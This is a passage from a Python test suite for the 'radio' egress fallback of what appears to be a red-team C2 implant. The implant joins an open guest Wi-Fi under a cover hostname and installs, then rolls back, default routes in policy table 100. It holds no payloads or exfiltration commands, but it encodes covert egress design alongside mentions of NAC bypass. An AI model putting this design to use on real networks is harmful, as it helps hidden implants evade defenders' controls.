                # removed": the fake's key normalised four of the eight
                # type words, so for `local` the route simply stayed and
                # the test passed on the opposite branch.
                self.assertEqual(self.kernel_table_routes,
                                 ["default via 192.168.9.1 dev wlan0"],
                                 "the install left the operator's `%s` "
                                 "default in the table, so nothing here "
                                 "is about putting it back: %r"
                                 % (kind, self.kernel_table_routes))
                del ran[:]

                beacon.stop()

                joined = [" ".join(argv) for argv in ran]
                self.assertIn("ip route replace table 100 %s" % theirs,
                              joined,
                              "it was not replayed: %r" % (joined,))
                self.assertIn(theirs, self.kernel_table_routes,
                              "it was not put back: %r"
                              % (self.kernel_table_routes,))
                self.reset_kernel()

        for kind in ("broadcast", "anycast", "multicast"):
            with self.subTest(blocks_the_install=kind):
                theirs = "%s default dev lo scope link" % kind
                beacon = self.beacon(tap=self.open_ssid())
                self.onboard(beacon)
                self.kernel_table_routes[:] = [theirs]
                ran = self.radio(beacon)

                answer = beacon._exec_egress("radio")

                self.assertIn("[error]", answer,
                              "the install reported success over a route "
                              "the kernel would not let it write")
                self.assertEqual(self.kernel_table_routes, [theirs],
                                 "the operator's route did not survive an "
                                 "install the kernel refused: %r"
                                 % (self.kernel_table_routes,))
                self.assertIsNone(beacon._radio_ledger(),
                                  "a displacement that never happened is on "
                                  "record")

                # **And the attempt is not made at all**, which is the
                # rule this file applies to four other radio refusals:
                # the kernel will not validate this rung's gateway while
                # a route of that type is in the table, and an
                # operator's route is not going away -- so every climb
                # for the life of the deployment associated with the
                # open SSID and completed a whole DHCP exchange under a
                # cover hostname before finding out. The loudest thing
                # this implant does, spent on a refusal readable for the
                # price of one `ip route show`.
                reason = beacon._egress_nothing_to_work_on("radio")
                self.assertIn("will refuse this rung's gateway", reason,
                              "the gate does not decline a climb the "
                              "kernel guarantees it will refuse: %r"
                              % reason)
                # **And at a metric too**, which the displacement reader
                # throws away: measured, `broadcast default dev X metric
                # 50` blocks the install exactly as the metric-less one
                # does and *survives* the attempt, so it blocks for
                # ever -- and the gate, reusing that reader, declined
                # nothing.
                self.kernel_table_routes[:] = ["%s metric 50" % theirs]
                self.assertIn(
                    "will refuse this rung's gateway",
                    beacon._egress_nothing_to_work_on("radio"),
                    "a blocked route at a metric was invisible to the gate")
                self.kernel_table_routes[:] = [theirs]
                del ran[:]
                self.assertIsNone(beacon._egress_task("radio"),
                                  "the decider offered the climb anyway")
                joined = [" ".join(argv) for argv in ran]
                self.assertEqual(
                    [c for c in joined
                     if c.startswith(("iw ", "dhclient", "ip addr replace",
                                      "ip link set"))], [],
                    "the radio went on the air to discover a refusal the "
                    "table already guaranteed: %r" % (joined,))
                self.reset_kernel()

        # **And what the kernel does *not* refuse, which is most of
        # it.** The first form of this refusal declined on any line
        # whose first word was one of the three, and that is five wrong
        # answers out of six -- measured against the kernel with the
        # install `ip route replace default via 10.9.0.1 dev d0 table
        # 100`. The kernel resolves the gateway **inside table 100** and
        # refuses only when the best match for it is a typed route, so a
        # more specific route beside the typed default wins, a `tos`
        # route cannot match a tos-0 lookup, and a typed route that is
        # not a default may not cover the gateway at all.
        #
        # The cost of getting this wrong is not a wasted cycle: it is
        # the ladder inverted. `_way_out_out_of_order` gates rung 4 on
        # rung 3's *arithmetic*, not on rung 3 having been tried -- so a
        # permanent decline here walks the implant to the
        # **irreversible** rung having never once tried the reversible
        # one that would have worked.
        for seeded, why in (
                (["broadcast default dev lo scope link",
                  "10.0.0.0/24 dev wlan0 scope link"],
                 "a more specific route beside it wins the lookup"),
                (["broadcast default tos 0x04 dev lo scope link"],
                 "a tos route cannot match a tos-0 gateway lookup"),
                (["broadcast 10.9.0.255 dev lo scope link"],
                 "a broadcast-address route need not cover the gateway"),
                (["multicast 224.0.0.0/4 dev lo scope link"],
                 "a multicast policy route need not cover the gateway"),
                (["anycast 10.9.0.7 dev lo scope link"],
                 "an anycast host route need not cover the gateway"),
                (["blackhole default"], "a kill-switch is not a typed hop"),
                (["local default dev lo scope host"],
                 "the TPROXY recipe is not a typed hop"),
                (["unreachable 10.9.0.0/24"],
                 "a fail-closed prefix is not a typed hop")):
            with self.subTest(the_kernel_accepts=seeded[0]):
                beacon = self.beacon(tap=self.open_ssid())
                self.onboard(beacon)
                # **The fake `ip` installed**, which this sweep left
                # out: without it the gate's own `ip route show` runs
                # the real binary, fails, and the refusal is skipped --
                # so every assertion below passed whatever the rule
                # was. Three mutations survived it, which is how it was
                # found.
                self.radio(beacon)
                self.kernel_table_routes[:] = list(seeded)
                self.kernel_table_used = True

                reason = beacon._egress_nothing_to_work_on("radio")

                # Falsy and not `None`: this reader answers `""` for
                # "nothing to decline".
                self.assertFalse(
                    reason,
                    "the gate declined a climb the kernel accepts -- %s: %r"
                    % (why, reason))
                self.reset_kernel()

    def test_a_record_held_through_a_nexthop_object_goes_back_by_its_id(self):
        # `ip route show` prints one as `default nhid 7 via 10.0.0.1 dev
        # d0` -- the id *and* the hop it resolved to -- and handing that
        # back is `Error: Nexthop specification and nexthop id are
        # mutually exclusive.`, exit 2. So the *printed spec* is not a
        # spec `ip` takes; the **route** is, and `ip route replace table
        # 100 default nhid 7` restores it verbatim -- measured, for a
        # single hop and for a group, where it brings both legs back.
        #
        # An earlier version read the first fact and dropped the record,
        # which threw away an operator's route that one command could
        # have restored, under a trail line saying nothing could be
        # done. `nac_bypass` still refuses `nhid` outright and that
        # stays: its teardown bounces the bridge, which takes the
        # nexthop object with it, so there the id names nothing by the
        # time the replay runs.
        # **And the attribute dimension**, which the first form of the
        # rebuild threw away: it took everything before `nhid` plus the
        # id, and every token `ip route show` prints *after* the
        # resolved hop is the route rather than the nexthop. Measured on
        # a real kernel, each of these put back verbatim once the
        # attributes ride along -- and `src` is the one that bites,
        # because it decides which address the host's own traffic leaves
        # by, while `mtu` is the one that breaks a tunnel.
        for theirs, wanted in (
                ("default nhid 7 via 10.0.0.1 dev wlan0",
                 "default nhid 7"),
                ("default nhid 7 via 10.0.0.1 dev wlan0 src 10.0.0.9",
                 "default nhid 7 src 10.0.0.9"),
                ("default nhid 7 via 10.0.0.1 dev wlan0 proto static "
                 "src 10.0.0.9 mtu 1400",
                 "default nhid 7 proto static src 10.0.0.9 mtu 1400"),
                # A device-only nexthop object: `ip nexthop add id 9 dev
                # d0`, which the kernel prints without a `via` at all.
                ("default nhid 9 dev wlan0 src 10.0.0.9",
                 "default nhid 9 src 10.0.0.9"),
                # RFC 5549: the family word sits between `via` and the
                # address, so a two-token skip leaves the address behind
                # as an attribute and `ip` refuses the lot.
                ("default nhid 7 via inet6 fd00::1 dev wlan0 src 10.0.0.9",
                 "default nhid 7 src 10.0.0.9"),
                # A group, whose legs the kernel re-derives from the id:
                # `ip route show` puts them on continuation lines, which
                # the reader joins on.
                ("default nhid 10 src 10.0.0.9 nexthop via 10.0.0.1 "
                 "dev wlan0 weight 1 nexthop via 10.1.0.1 dev eth0 weight 1",
                 "default nhid 10 src 10.0.0.9"),
                # A **typed** nexthop-object route: `ip nexthop add id 5
                # blackhole` prints as `blackhole default nhid 5 dev lo`,
                # so the type word and the id travel together and the
                # `dev lo` the kernel prints is not a hop this may hand
                # back. Measured: `ip route replace table 100 blackhole
                # default nhid 5 src S` is rc 0 and restores it
                # verbatim, `dev lo` included.
                ("blackhole default nhid 5 dev lo src 10.0.0.9",
                 "blackhole default nhid 5 src 10.0.0.9")):
            with self.subTest(theirs=theirs):
                beacon = self.beacon(tap=self.open_ssid())
                self.onboard(beacon)
                self.kernel_table_routes[:] = [theirs]
                self.radio(beacon)
                self.assertNotIn("[error]", beacon._exec_egress("radio"))
                self.assertEqual(
                    beacon._radio_displaced, theirs,
                    "this test needs the reader to have recorded it")
                mine = beacon._radio_ledger()["installed"]

                # The replay, with this rung's own route still in the
                # table so that the retirement -- which fires when
                # there is nothing left to say -- does not hide what
                # the give-up did.
                self.kernel_table_routes[:] = [mine]
                self.kernel_addresses["10.88.0.1"] = 24
                ran = self.radio(beacon)
                beacon._radio_replay_ledger(True)

                joined = [" ".join(argv) for argv in ran]
                self.assertIn("ip route replace table 100 %s" % wanted,
                              joined,
                              "the route was not put back by its id with "
                              "its own attributes: %r" % (joined,))
                self.assertEqual(
                    [c for c in joined if "route replace" in c
                     and ("via" in c.split() or "dev" in c.split()
                          or "weight" in c.split()
                          or "nexthop" in c.split())], [],
                    "a nexthop specification was handed back beside the "
                    "id, which the kernel refuses: %r" % (joined,))
                self.assertIsNone(
                    beacon._radio_ledger(),
                    "the record outlived the replay that used it")
                self.reset_kernel()

    def test_a_typed_route_that_is_not_a_default_is_refused(self):
        # The shape check asked its question in two steps -- zero the
        # device, then refuse if there is no device *and* no type word
        # -- and the two did not compose: a `local 10.0.0.0/8 dev lo`
        # had its device zeroed by the first and was then exempted from
        # the refusal by the second, so a record of a route that is not
        # a default at all went to `ip route replace`.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        for spec in ("local 10.0.0.0/8 dev lo",
                     "blackhole 10.0.0.0/8",
                     "throw 192.168.0.0/16",
                     "default via 10.0.0.1",
                     "default via 10.0.0.1 dev",
                     "local",
                     "unreachable",
                     # **A routing table of its own**, which the kernel
                     # takes the *last* of: `ip route replace table 100
                     # default nhid 7 table 200 src S` is rc 0 and lands
                     # in table 200, and `table main` lands a default
                     # route in the host's real routing table --
                     # measured. `ip route show table 100` never prints
                     # the table it was asked about, so this reader can
                     # never produce one, which makes a `table` token
                     # corruption or a plant.
                     "default via 10.0.0.1 dev wlan0 table 200",
                     "default via 10.0.0.1 dev wlan0 table main",
                     "default nhid 7 table 200 src 10.0.0.9",
                     "blackhole default table 254"):
            with self.subTest(spec=spec):
                beacon._way_out_write(
                    "way_out_radio.route",
                    {"version": 2,
                     "installed": "default via 1.2.3.4 dev wlan0",
                     "displaced": spec})
                ran = self.radio(beacon)
                beacon._radio_replay_ledger(True)
                joined = [" ".join(argv) for argv in ran]
                self.assertEqual(
                    [c for c in joined if "route replace" in c], [],
                    "a record that is not a default this rung writes went "
                    "to the kernel: %r" % (joined,))

    def test_a_typed_record_with_a_device_is_replayed_by_the_sweep(self):
        # `local default dev lo scope host` -- the TPROXY recipe -- is
        # the typed shape that *does* carry a device, so it is the one
        # that meets the replay's device check. Written straight into
        # the record rather than seeded in the table, because that is
        # the state a killed process leaves and because it is what makes
        # the fixture's sysfs tree answer for a host rather than for one
        # interface.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        theirs = "local default dev lo scope host"
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        record = beacon._radio_ledger()
        record["displaced"] = theirs
        beacon._way_out_write("way_out_radio.route", record)

        restarted = self.beacon(tap=self.open_ssid())
        self.onboard(restarted)
        ran = self.radio(restarted)
        restarted._way_out_sweep_radio()

        joined = [" ".join(argv) for argv in ran]
        self.assertIn("ip route replace table 100 %s" % theirs, joined,
                      "a typed record naming a device that exists was "
                      "refused: %r" % (joined,))
        self.assertIn(theirs, self.kernel_table_routes)

    def test_a_non_unicast_record_is_replayed_rather_than_refused(self):
        # It has no `dev` at all -- `blackhole default` is the whole
        # spec -- and the shape check required one, so the record of an
        # operator's kill-switch would have been dropped unreplayed.
        # `ip route replace blackhole default table 100` puts it back:
        # measured.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        theirs = "blackhole default"
        self.kernel_table_routes[:] = [theirs]
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))

        restarted = self.beacon(tap=self.open_ssid())
        self.onboard(restarted)
        ran = self.radio(restarted)
        restarted._way_out_sweep_radio()

        joined = [" ".join(argv) for argv in ran]
        self.assertIn("ip route replace table 100 %s" % theirs, joined,
                      "a record with no device was refused: %r" % (joined,))
        self.assertIn(theirs, self.kernel_table_routes)

    def test_giving_up_on_a_shape_keeps_what_the_rung_installed(self):
        # Two sibling branches of the give-up still removed the whole
        # record -- a shape this rung does not write, and a device that
        # is gone -- so `installed` went with it. Measured over four
        # processes: the rung's own route left in the table, the next
        # climb recording it as a displacement, and the sweep after
        # that installing an open guest network's gateway as the
        # operator's default. One branch had the ruling and its two
        # siblings did not.
        for spec in ("nonsense", "default via 10.0.0.1 dev gone0"):
            with self.subTest(spec=spec):
                beacon = self.beacon(tap=self.open_ssid())
                self.onboard(beacon)
                self.radio(beacon)
                self.assertNotIn("[error]", beacon._exec_egress("radio"))
                mine = beacon._radio_ledger()["installed"]
                beacon._way_out_write(
                    "way_out_radio.route",
                    {"version": 2, "installed": mine, "displaced": spec})
                # And this rung's own route still in the table, so the
                # retirement does not fire for another reason.
                self.kernel_table_routes[:] = [mine]
                self.kernel_addresses["10.88.0.1"] = 24

                root = os.path.join(self.root, "sysfs-gone")
                os.makedirs(os.path.join(root, "wlan0"), exist_ok=True)
                self.radio(beacon)
                with mock.patch.object(beacon_mod, "_RADIO_SYSFS", root):
                    beacon._radio_replay_ledger(True)

                record = beacon._radio_ledger()
                self.assertIsNotNone(
                    record,
                    "giving up on %r took `installed` with it" % spec)
                self.assertEqual(record["installed"], mine)
                self.assertEqual(record["displaced"], "")
                del self.kernel_table_routes[:]
                del self.kernel_rules[:]
                self.kernel_addresses.clear()

    def test_a_failed_install_records_nothing_in_memory_either(self):
        # The in-memory ledger was set *above* the `ip route replace`,
        # which is the mistake the comment beside the durable half
        # describes -- and an open network handing an off-subnet router
        # makes that command fail. The teardown then believed it had
        # displaced a route it never touched, refused to replay it
        # because the table still held it, said the table held "neither
        # this rung's own route nor nothing" about that very route, and
        # told rung 4 the radio rung could not be rolled back. After a
        # rollback that changed nothing.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        theirs = "default via 10.77.0.1 dev wlan0"
        self.kernel_table_routes[:] = [theirs]
        self.kernel_addresses["10.77.0.9"] = 24
        self.radio(beacon, fail_at="ip route replace")

        answer = beacon._exec_egress("radio")

        self.assertIn("[error]", answer)
        self.assertEqual(beacon._radio_displaced, "",
                         "a displacement that never happened is in memory")
        self.assertNotIn("not** put back", answer,
                         "the answer refuses to replay a route it never "
                         "displaced: %r" % answer)
        self.assertIn(theirs, self.kernel_table_routes)

    def test_a_teardown_whose_replay_the_kernel_refuses_says_so(self):
        # The exit status was read and then not used in the claim: the
        # sentence still said "every step the rung could have taken has
        # been rolled back" with `rolled` true, so rung 4 reported the
        # radio rung had gone first and the trail said the teardown
        # finished -- while the operator's route was missing from table
        # 100 and only a warning log said so. The precondition arm one
        # branch up had this right.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        theirs = "default via 10.77.0.1 dev wlan0"
        self.kernel_table_routes[:] = [theirs]
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        self.assertEqual(beacon._radio_displaced, theirs)

        self.radio(beacon, fail_at="ip route replace")
        answer, rolled = beacon._radio_rollback_report(
            "wlan0", "192.168.9.42", "a step of this rung failed")

        self.assertFalse(rolled,
                         "a teardown that could not put the operator's "
                         "route back said it finished")
        self.assertIn("could not be put back", answer,
                      "the refusal is not in the sentence that goes on the "
                      "trail: %r" % answer)
        self.assertIsNotNone(beacon._radio_ledger())

    def test_every_way_out_of_a_rollback_names_a_pending_displacement(self):
        # Four returns past the replay, and the clause was appended to
        # two of them. The two that dropped it are the ones for a kernel
        # that could not be asked what is left -- exactly when the
        # operator needs both facts.
        for refuse in ("ip -o addr show dev", "ip rule show table"):
            with self.subTest(refuse=refuse):
                beacon = self.beacon(tap=self.open_ssid())
                self.onboard(beacon)
                theirs = "default via 10.77.0.1 dev wlan0"
                self.kernel_table_routes[:] = [theirs]
                self.kernel_addresses["10.77.0.9"] = 24
                self.radio(beacon)
                self.assertNotIn("[error]", beacon._exec_egress("radio"))
                # The table has moved on, so the replay is refused...
                self.kernel_table_routes[:] = ["default via 10.88.0.9 "
                                               "dev wlan0"]
                # ...and the kernel will not say what is left either.
                self.radio(beacon, fail_at=refuse)
                answer, rolled = beacon._radio_rollback_report(
                    "wlan0", "192.168.9.42", "a step of this rung failed")

                self.assertFalse(rolled)
                self.assertIn("not** put back", answer,
                              "a sentence that names what the kernel could "
                              "not be asked and not the route still "
                              "displaced: %r" % answer)
                del self.kernel_table_routes[:]
                del self.kernel_rules[:]
                self.kernel_addresses.clear()

    def test_an_unreadable_table_stops_the_install(self):
        # Both replays and the audit refuse a table they could not
        # read; the one actor with a **destructive** command laundered
        # it into "there was nothing to displace", so the `ip route
        # replace` went out blind and an operator's route was destroyed
        # with `displaced: ""` on record.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        theirs = "default via 10.77.0.1 dev wlan0"
        self.kernel_table_routes[:] = [theirs]
        self.kernel_addresses["10.77.0.9"] = 24
        ran = self.radio(beacon, fail_at="ip route show table")

        answer = beacon._exec_egress("radio")

        self.assertIn("[error]", answer)
        joined = [" ".join(argv) for argv in ran]
        self.assertEqual([c for c in joined if "route replace" in c], [],
                         "the install wrote into a table it could not "
                         "read: %r" % (joined,))
        self.assertIn(theirs, self.kernel_table_routes)
        self.assertIsNone(beacon._radio_ledger())

    def test_a_tos_route_is_a_different_key_and_is_not_the_displacement(self):
        # Measured on a real kernel: `ip route add default via X table
        # 100 tos 0x04` sits beside a plain default, `ip route show`
        # prints the tos one **first**, and `ip route replace default
        # via Y dev Z table 100` leaves it untouched. The reader stopped
        # at the first metric-less default, so an operator with a
        # tos-scoped policy route had *that* recorded as the
        # displacement while their real default -- the one the install
        # actually overwrote -- was never reached, never recorded, and
        # gone. `metric` was skipped as "a different key" and `tos`,
        # named in the same docstring as part of the same key, was not.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        scoped = "default tos 0x04 via 10.50.0.9 dev wlan0"
        real = "default via 10.50.0.254 dev wlan0"
        self.kernel_table_routes[:] = [scoped, real]
        self.kernel_addresses["10.50.0.9"] = 24
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))

        self.assertEqual(beacon._radio_displaced, real,
                         "the record names the tos route, which the install "
                         "never touched, instead of the default it did: %r"
                         % (beacon._radio_displaced,))
        self.assertIn(scoped, self.kernel_table_routes,
                      "a route at another tos was taken: %r"
                      % (self.kernel_table_routes,))

        beacon.stop()

        self.assertIn(real, self.kernel_table_routes,
                      "the operator's real default was not put back: %r"
                      % (self.kernel_table_routes,))
        self.assertIn(scoped, self.kernel_table_routes)

    def test_giving_up_keeps_what_tells_this_rungs_route_from_an_operators(
            self):
        # The whole record was removed, and `installed` is the half that
        # stops a *later* install reading this rung's own leftover route
        # as an operator's. Measured over six processes: the record went
        # at start four, the rung's route was still in the table, start
        # five recorded it as a displacement and start six replayed it
        # -- verbatim the Critical this file exists to prevent, reached
        # through its own give-up path.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        theirs = "default via 10.77.0.1 dev wlan0"
        self.kernel_table_routes[:] = [theirs]
        self.kernel_addresses["10.77.0.9"] = 24
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        mine = beacon._radio_ledger()["installed"]
        # And an operator's newer route, so every sweep refuses.
        self.kernel_table_routes[:] = ["default via 10.88.0.9 dev wlan0"]

        # The table still holds this rung's own route, so the replay is
        # *allowed* -- and the kernel refuses the command. That is the
        # path where the record still has something to say when the
        # budget runs out.
        self.kernel_table_routes[:] = [mine]
        for start in (1, 2, 3):
            restarted = self.beacon(tap=self.open_ssid())
            self.onboard(restarted)
            self.radio(restarted, fail_at="ip route replace")
            restarted._way_out_sweep_radio()
            self.kernel_table_routes[:] = [mine]

        record = restarted._radio_ledger()
        self.assertIsNotNone(
            record,
            "giving up took `installed` with it, so the next install "
            "reads this rung's own route as an operator's")
        self.assertEqual(record["displaced"], "",
                         "the displacement is still claimed after giving "
                         "up on it: %r" % (record,))
        self.assertEqual(record["installed"], mine)
        self.assertNotIn("tries", record)

    def test_the_record_is_kept_when_the_kernel_refuses_the_delete(self):
        # The `del`'s exit status was discarded and the record retired
        # anyway, so this rung's own `default via <a guest AP's
        # gateway>` could be left in the operator's policy table with
        # the record that named it deleted -- and the *next* process's
        # install then reads that route as an operator's, which is
        # verbatim the harm the record exists to prevent. The kernel
        # answers exit 2, `No such process`, for a route whose gateway
        # has moved on.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        record = beacon._radio_ledger()
        self.assertEqual(record["displaced"], "")
        # Something moved the route, so the rung's `del` names nothing.
        self.kernel_table_routes[:] = [record["installed"]]
        self.kernel_addresses["10.88.0.1"] = 24     # keeps it alive

        self.radio(beacon, fail_at="ip route del")
        beacon.stop()

        self.assertIsNotNone(
            beacon._radio_ledger(),
            "the record was retired with this rung's own route still in "
            "the operator's table: %r" % (self.kernel_table_routes,))

    def test_a_table_the_kernel_calls_nonexistent_is_an_empty_table(self):
        # `ip route show table 100` answers `Error: ipv4: FIB table does
        # not exist.` with **exit 2** until something puts a route in it
        # -- measured, and that is the first deployment of every drop
        # box. Read as "could not be asked", it refused every replay and
        # kept every record on exactly the devices with nothing in the
        # table to protect.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        theirs = "default via 10.77.0.1 dev wlan0"
        self.kernel_table_routes[:] = [theirs]
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))

        restarted = self.beacon(tap=self.open_ssid())
        self.onboard(restarted)
        ran = self.radio(restarted)
        real = restarted._radio_run

        def no_such_table(argv):
            if argv[:4] == ["ip", "route", "show", "table"]:
                ran.append(list(argv))
                return 2, ("Error: ipv4: FIB table does not exist.\n"
                           "Dump terminated\n")
            return real(argv)

        with mock.patch.object(restarted, "_radio_run", no_such_table):
            restarted._way_out_sweep_radio()

        joined = [" ".join(argv) for argv in ran]
        self.assertTrue([c for c in joined if "route replace" in c],
                        "the replay was refused for a table the kernel "
                        "called empty by construction: %r" % (joined,))

    def test_an_unreadable_table_is_not_replayed_into(self):
        # `None` is falsy, so a table nobody could read passed the
        # precondition and the replay went out blind: one trail line
        # then carried `route_left: null` -- "I could not read that
        # table" -- beside `rolled: true` -- "I put the route back".
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        theirs = "default via 10.77.0.1 dev wlan0"
        self.kernel_table_routes[:] = [theirs]
        self.kernel_addresses["10.77.0.9"] = 24
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))

        restarted = self.beacon(tap=self.open_ssid())
        self.onboard(restarted)
        ran = self.radio(restarted, fail_at="ip route show table")
        restarted._way_out_sweep_radio()

        joined = [" ".join(argv) for argv in ran]
        self.assertEqual([c for c in joined if "route replace" in c], [],
                         "the replay went out into a table it could not "
                         "read: %r" % (joined,))
        swept = [entry for entry in self.trail(restarted)
                 if entry.get("event") == "sweep"][-1]
        self.assertIsNone(swept["route_left"])
        self.assertFalse(swept["rolled"],
                         "one line claimed both that the table could not be "
                         "read and that the route was put back: %r"
                         % (swept,))

    def test_a_mark_the_kernel_could_not_be_asked_about_is_not_an_empty_one(
            self):
        # `found: []` is a positive claim -- "nothing of this rung's was
        # found" -- where the truth is that the kernel could not be
        # asked. The sibling field carries exactly that distinction and
        # the page makes a point of it.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.radio(beacon)
        with mock.patch.object(beacon, "_radio_marked", lambda: None):
            with self.assertLogs("raccoon.c2", level="WARNING"):
                beacon._way_out_sweep_radio()

        swept = [entry for entry in self.trail(beacon)
                 if entry.get("event") == "sweep"][-1]
        self.assertIsNone(swept["found"],
                          "a reading nobody could take was reported as an "
                          "empty one: %r" % (swept,))

    def test_a_refusal_to_replay_counts_towards_giving_up(self):
        # It returned before the counter, so a record the sweep refuses
        # to replay was retried at every start for ever -- six starts
        # measured, six identical lines -- which is the harm the counter
        # was built beside, one branch over.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        theirs = "default via 10.77.0.1 dev wlan0"
        self.kernel_table_routes[:] = [theirs]
        self.kernel_addresses["10.77.0.9"] = 24
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        # And the operator's own newer route, so every sweep refuses.
        self.kernel_table_routes[:] = ["default via 10.88.0.9 dev wlan0"]

        kept = []
        for start in (1, 2, 3):
            with self.subTest(start=start):
                restarted = self.beacon(tap=self.open_ssid())
                self.onboard(restarted)
                self.radio(restarted)
                restarted._way_out_sweep_radio()
                kept.append(restarted._radio_ledger() is not None)
        self.assertEqual(kept, [True, True, False],
                         "a record the sweep will not replay was retried "
                         "for ever: %r" % (kept,))

    def test_a_record_with_nothing_displaced_does_not_outlive_the_rung(self):
        # The ordinary deployment displaces nothing -- an empty table
        # 100 -- and the record's removal was gated on a displacement,
        # so the file became immortal: `installed` alone is a truthy
        # record, and the sweep's "no mark was left, and a route it
        # displaced was still recorded" branch then wrote `rolled: true`
        # on the trail at **every start, for ever**, about a route
        # nobody displaced. Measured over three restarts. That is the
        # harm the give-up counter exists to stop, one branch over, as a
        # positive claim rather than a complaint.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.assertEqual(self.kernel_table_routes, [])
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        record = beacon._radio_ledger()
        self.assertEqual(record["displaced"], "",
                         "this test is about an install that displaced "
                         "nothing: %r" % (record,))

        beacon.stop()

        self.assertIsNone(beacon._radio_ledger(),
                          "the record outlived the rung whose route it "
                          "describes")
        # And three starts afterwards say nothing about a sweep, because
        # there is nothing to sweep.
        for start in (1, 2, 3):
            with self.subTest(start=start):
                again = self.beacon(tap=self.open_ssid())
                self.onboard(again)
                self.radio(again)
                again._way_out_sweep_radio()
                self.assertEqual(
                    [entry for entry in self.trail(again)
                     if entry.get("event") == "sweep"], [],
                    "a clean box wrote a sweep line claiming a route had "
                    "been displaced and rolled back")

        # And the same state reached the other way, which is the one the
        # file exists for: a process **killed** after an install that
        # displaced nothing, so the record is still there and its
        # `displaced` is empty. The sweep's branch asked whether a
        # record existed rather than whether a route had been
        # displaced, so this is where the false line came from.
        killed = self.beacon(tap=self.open_ssid())
        self.onboard(killed)
        self.radio(killed)
        self.assertNotIn("[error]", killed._exec_egress("radio"))
        self.assertEqual(killed._radio_ledger()["displaced"], "")
        del self.kernel_rules[:]            # something else took the marks
        self.kernel_addresses.clear()

        after = self.beacon(tap=self.open_ssid())
        self.onboard(after)
        ran = self.radio(after)
        with self.assertLogs("raccoon.c2", level="WARNING") as logs:
            after._way_out_sweep_radio()

        # It **says** something, and what it says is true: this branch
        # used to skip the audit, the retirement and the trail whenever
        # `displaced` was empty, so every start for the life of the
        # deployment ran one command, found no mark, and returned --
        # while the guest AP's gateway sat in the operator's table, the
        # lease address stayed on the radio, and the trail never
        # mentioned any of it.
        swept = [entry for entry in self.trail(after)
                 if entry.get("event") == "sweep"][-1]
        self.assertFalse(swept["rolled"],
                         "a record of an install that displaced nothing was "
                         "reported as a route rolled back: %r" % (swept,))
        self.assertIn("installed", swept["why"])
        self.assertEqual(swept["route_left"],
                         "default via 192.168.9.1 dev wlan0",
                         "the route this rung left in the operator's table "
                         "was not named: %r" % (swept,))
        self.assertIn("an earlier run of this process installed",
                      "\n".join(logs.output))
        joined = [" ".join(argv) for argv in ran]
        self.assertEqual([c for c in joined if "route replace" in c], [],
                         "nothing was displaced, so nothing is replayed")
        self.assertIsNotNone(
            after._radio_ledger(),
            "the record was retired with this rung's own route still in "
            "the table")

    def test_the_replay_will_not_take_out_a_route_it_does_not_know(self):
        # The record carries `installed` for exactly this question --
        # it is how a later process tells its own route from an
        # operator's -- and the install asked it while the replay did
        # not. Measured: an operator's *newer* default, put in table 100
        # after the install and before the sweep, destroyed by `ip route
        # replace` of a route from the last deployment, with
        # `route_left: ""` and a clean line on the trail. The window is
        # unbounded -- a power cut, or the block turned off and on
        # between deployments, which the page tells an operator to do.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        theirs = "default via 10.77.0.1 dev wlan0"
        self.kernel_table_routes[:] = [theirs]
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))

        # The process is killed, and the operator puts a different route
        # in that table before the next one starts.
        newer = "default via 10.88.0.9 dev wlan0"
        self.kernel_table_routes[:] = [newer]
        self.kernel_addresses["10.88.0.1"] = 24

        restarted = self.beacon(tap=self.open_ssid())
        self.onboard(restarted)
        ran = self.radio(restarted)
        with self.assertLogs("raccoon.c2", level="WARNING") as logs:
            restarted._way_out_sweep_radio()

        joined = [" ".join(argv) for argv in ran]
        self.assertEqual([c for c in joined if "route replace" in c], [],
                         "the replay took out a route it does not know: %r"
                         % (joined,))
        self.assertEqual(self.kernel_table_routes, [newer],
                         "the operator's newer route was destroyed")
        self.assertIn("neither this rung's own route nor nothing",
                      "\n".join(logs.output))
        swept = [entry for entry in self.trail(restarted)
                 if entry.get("event") == "sweep"][-1]
        self.assertEqual(swept["route_left"], newer,
                         "the sweep said nothing about the route it found "
                         "instead: %r" % (swept,))
        self.assertFalse(swept["rolled"])
        self.assertIsNotNone(
            restarted._radio_ledger(),
            "the record of a displacement nothing has put back was dropped")

    def test_a_repeats_clean_stop_puts_back_the_first_attempts_route(self):
        # The file carried a displacement across a repeat and the
        # in-memory ledger did not, so in a **second** process -- the
        # ordinary case, since the file exists because the first one
        # died -- the rollback replayed nothing, removed nothing, and
        # returned "every step the rung could have taken has been rolled
        # back". That is the path with no next start to heal it:
        # `systemctl stop`, an operator pulling the box, and a complete
        # removal, which now deletes the record.
        first = self.beacon(tap=self.open_ssid())
        self.onboard(first)
        theirs = "default via 10.77.0.1 dev wlan0"
        self.kernel_table_routes[:] = [theirs]
        self.kernel_addresses["10.77.0.9"] = 24     # keeps their route alive
        self.radio(first)
